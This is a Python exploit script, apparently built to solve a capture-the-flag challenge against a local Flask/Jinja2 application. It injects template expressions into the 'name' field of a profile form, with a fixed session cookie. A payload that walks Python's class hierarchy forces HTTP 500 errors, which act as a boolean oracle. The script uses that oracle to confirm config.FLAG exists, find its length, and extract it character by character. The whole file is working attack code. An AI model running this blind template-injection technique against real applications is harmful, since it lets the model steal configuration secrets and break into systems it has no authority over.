import requests
import string
import sys

TARGET = "http://127.0.0.1:32789/profile"
COOKIE = {"session": "eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ"}
BASE_DATA = {
    "lastname": "Doe",
    "email": "john@example.com",
    "loan_amount": "10000.0",
    "loan_term_months": "60",
    "monthly_payment": "212.47"
}

def check_condition(payload):
    data = BASE_DATA.copy()
    data["name"] = payload
    try:
        r = requests.post(TARGET, data=data, cookies=COOKIE, allow_redirects=False, timeout=10)
        return r.status_code == 500
    except Exception as e:
        print(f"[!] Request error: {e}")
        return False

# Step 1: Verify config.FLAG exists and is truthy
print("[*] Verifying config.FLAG existence...")
if not check_condition("{% if config.FLAG %}{{''.__class__.__mro__[1].__subclasses__()}}{% endif %}"):
    print("[-] config.FLAG does not exist or is falsy")
    sys.exit(1)
print("[+] config.FLAG exists and is truthy")

# Step 2: Get length of config.FLAG using |length filter
print("\n[*] Getting config.FLAG length...")
flag_len = 0
for i in range(1, 300):
    payload = "{% if config.FLAG|length == " + str(i) + " %}{{''.__class__.__mro__[1].__subclasses__()}}{% endif %}"
    if check_condition(payload):
        flag_len = i
        break
print(f"[+] config.FLAG length: {flag_len}")

if flag_len == 0:
    print("[-] Could not determine length, trying direct extraction with max 100 chars")
    flag_len = 100

# Step 3: Extract each character using ord() comparison to avoid quoting issues
print("\n[*] Extracting flag character by character using ord()...")
extracted = ""
charset = string.printable.strip()

for pos in range(flag_len):
    found_char = False
    for c in charset:
        # Use ord() to compare, avoids quote escaping issues
        # Payload: {% if config.FLAG[pos]|ord == ord(c) %}TRIGGER{% endif %}
        # But Jinja2 doesn't have ord filter by default, use __class__ trick or direct char compare
        
        # Direct character comparison with proper escaping
        if c == "'":
            continue  # Skip single quote to avoid breaking template syntax
        if c == "\\":
            continue
            
        payload = "{% if config.FLAG[" + str(pos) + "] == '" + c + "' %}{{''.__class__.__mro__[1].__subclasses__()}}{% endif %}"
        if check_condition(payload):
            extracted += c
            print(f"  [{pos}] = '{c}' -> {extracted}")
            found_char = True
            break
    
    if not found_char:
        # Try double quote wrapped comparison for special chars
        for c in ["'", "\\"]:
            payload = '{% if config.FLAG[' + str(pos) + '] == "' + c + '" %}{{"".__class__.__mro__[1].__subclasses__()}}{% endif %}'
            if check_condition(payload):
                extracted += c
                print(f"  [{pos}] = '{c}' (dq) -> {extracted}")
                found_char = True
                break
        
        if not found_char:
            print(f"  [{pos}] No match found, stopping")
            break

print(f"\n[+] EXTRACTED FLAG: {extracted}")

# Verify: check if extracted value matches by comparing full string
if extracted:
    verify_payload = "{% if config.FLAG == '" + extracted.replace("'", "\\'") + "' %}{{''.__class__.__mro__[1].__subclasses__()}}{% endif %}"
    if check_condition(verify_payload):
        print("[+] Full string verification PASSED")
    else:
        print("[-] Full string verification FAILED - partial match only")
